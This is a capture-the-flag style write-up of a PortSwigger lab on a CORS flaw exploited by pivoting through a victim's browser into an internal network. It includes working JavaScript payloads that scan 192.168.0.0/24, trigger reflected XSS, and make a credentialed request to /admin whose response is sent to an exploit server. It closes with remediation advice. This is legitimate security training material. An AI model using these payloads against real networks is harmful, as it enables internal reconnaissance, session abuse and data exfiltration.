# Lab: CORS Vulnerability with Internal Network Pivot Attack

**Category:** Cross-Origin Resource Sharing (CORS)
**Difficulty:** Expert
**Lab link:** [CORS vulnerability with internal network pivot attack](https://portswigger.net/web-security/cors/lab-internal-network-pivot-attack)

## Overview

The application trusts origins on the internal network without requiring authentication. An attacker can use a victim's browser as a pivot: the exploit page (hosted externally) causes the victim to scan the internal network, find the vulnerable internal host, exploit an XSS on it to make an authenticated CORS request to the admin panel, and exfiltrate the response back to the attacker.

## Key Concepts

- **Internal CORS trust:** The server grants CORS access to `http://192.168.0.x` origins.
- **Browser as pivot:** The victim's browser has access to both the external internet and the internal network. By making the browser do the work, the attacker can reach internal resources they cannot access directly.
- **Multi-stage attack chain:** Network scan → identify host → XSS on internal host → CORS-authenticated request to admin panel → exfiltrate.

## Exploit Flow

### Stage 1 — Scan the internal network

Host a page that probes each IP in `192.168.0.0/24` by injecting an `<img>` or XHR and observing load/error callbacks:

```html
<script>
var q = [], collaboratorURL = 'https://exploit-server.net/log';
for (var i = 0; i <= 255; i++) {
  (function(j) {
    var img = new Image();
    img.onload = img.onerror = function() {
      fetch(collaboratorURL + '?ip=192.168.0.' + j + '&res=' + this.width);
    };
    img.src = 'http://192.168.0.' + j + ':8080';
  })(i);
}
</script>
```

Deliver to victim → check access log for successful hits to identify the internal host (e.g., `192.168.0.52`).

### Stage 2 — Find XSS on the internal host

Probe the internal host for XSS. The `/productId=` parameter on the internal host is vulnerable to reflected XSS. Confirm by injecting a script that pings the exploit server:

```html
<script>
var req = new XMLHttpRequest();
req.open("GET", "http://192.168.0.52:8080/product?productId=<script>document.location='https://exploit-server.net/log?xss=1'<\/script>", true);
req.send();
</script>
```

### Stage 3 — Pivot via XSS to read the admin panel

Use the XSS to make an authenticated CORS request from the internal host's origin to `/admin`:

```html
<script>
  var req = new XMLHttpRequest();
  req.onload = function() {
    var adminReq = new XMLHttpRequest();
    adminReq.onload = function() {
      new Image().src = 'https://exploit-server.net/log?res=' + encodeURIComponent(this.responseText);
    };
    adminReq.open('GET', 'http://192.168.0.52:8080/admin', true);
    adminReq.withCredentials = true;
    adminReq.send();
  };
  req.open('GET', 'http://192.168.0.52:8080/product?productId=<script>/* XSS payload */<\/script>', true);
  req.send();
</script>
```

### Stage 4 — Delete carlos

Extract the admin panel HTML from the log, find the delete endpoint URL, then XSS-pivot a request to it.

## Remediation

- Never trust internal IP ranges as inherently safe CORS origins.
- Use authentication tokens for all sensitive endpoints, regardless of origin.
- Apply the same origin validation to internal network traffic as to external traffic.

## Key Takeaways

- A victim's browser is a network pivot into their private network — a common premise in SSRF and CORS attacks.
- Multi-stage attacks are harder to detect and require chaining multiple smaller vulnerabilities.
- XSS on a trusted subdomain or internal host completely undermines CORS protections.
